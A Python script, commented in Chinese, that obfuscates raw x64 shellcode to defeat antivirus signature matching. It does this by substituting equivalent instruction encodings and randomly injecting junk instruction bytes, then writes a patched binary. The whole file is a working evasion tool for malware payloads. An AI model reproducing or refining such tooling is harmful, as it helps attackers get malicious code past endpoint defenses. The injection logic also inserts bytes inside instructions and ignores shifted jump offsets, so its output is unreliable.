#!/usr/bin/env python3
"""
Shellcode Patch — 同义指令替换 + 花指令注入
破坏杀软静态特征码匹配。
"""
import argparse
import math
import random
import sys
from pathlib import Path

X64_SYNONYMS = {
    b'\x48\x31\xc0': b'\x48\x33\xc0\x90',
    b'\x48\x31\xd2': b'\x48\x33\xd2\x90',
    b'\x48\x31\xc9': b'\x48\x33\xc9\x90',
    b'\x48\x31\xdb': b'\x48\x33\xdb\x90',
    b'\x48\x31\xf6': b'\x48\x33\xf6\x90',
    b'\x48\x31\xff': b'\x48\x33\xff\x90',
}

JUNK_CHUNKS = [
    b'\x90',
    b'\x90\x90',
    b'\x48\x87\xc0\x48\x87\xc0',
    b'\x48\xff\xc0\x48\xff\xc8',
    b'\x50\x58',
    b'\xEB\x00',
]


def patch_synonyms(data: bytes) -> bytes:
    for orig, repl in X64_SYNONYMS.items():
        data = data.replace(orig, repl)
    return data


def inject_junk(data: bytes, density: float = 0.02) -> bytes:
    """按 density 比例随机插入花指令。跳过 call/jmp/ret 附近。"""
    if isinstance(density, bool) or not math.isfinite(density) or not (0.0 <= density <= 1.0):
        raise ValueError(f"density must be between 0.0 and 1.0, got {density!r}")
    result = bytearray()
    for b in data:
        result.append(b)
        if b in (0xE8, 0xE9, 0xC3, 0xC2, 0xEB, 0xFF, 0x0F):
            continue
        if random.random() < density:
            result.extend(random.choice(JUNK_CHUNKS))
    return bytes(result)


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Apply x64 synonymous instruction substitution and junk byte injection to raw shellcode."
    )
    parser.add_argument("in_file", help="Input raw shellcode file")
    parser.add_argument("density", nargs="?", type=float, default=0.02, help="Junk insertion density (default: 0.02)")
    return parser.parse_args(argv)


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    in_file = args.in_file
    density = args.density
    if isinstance(density, bool) or not math.isfinite(density) or not (0.0 <= density <= 1.0):
        raise ValueError(f"density must be between 0.0 and 1.0, got {density!r}")
    with open(in_file, "rb") as f:
        data = f.read()
    print(f"[*] Input:  {len(data)} bytes")
    data = patch_synonyms(data)
    print(f"[*] Synonym patch: {len(data)} bytes")
    data = inject_junk(data, density)
    print(f"[*] Junk (density={density}): {len(data)} bytes")
    p = Path(in_file)
    base = str(p.with_suffix("")) if p.suffix.lower() == ".bin" else in_file
    out_file = f"{base}_patched.bin"
    with open(out_file, "wb") as f:
        f.write(data)
    print(f"[+] {out_file}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
